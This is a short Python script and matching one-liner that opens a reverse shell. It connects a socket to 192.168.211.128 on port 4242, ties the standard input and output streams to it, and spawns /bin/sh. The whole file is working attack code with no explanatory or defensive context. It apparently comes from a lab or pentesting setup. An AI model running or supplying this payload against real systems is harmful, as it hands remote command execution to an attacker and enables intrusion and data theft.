import socket
import os
import pty

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)

s.connect(("192.168.211.128", 4242))

os.dup2(s.fileno(), 0) # stdin
os.dup2(s.fileno(), 1) # stdout
os.dup2(s.fileno(), 2) # stderr

pty.spawn("/bin/sh")

# Oneliner
# python -c 'import socket,os,pty;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"192.168.211.128\",4242));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);pty.spawn(\"/bin/sh\")'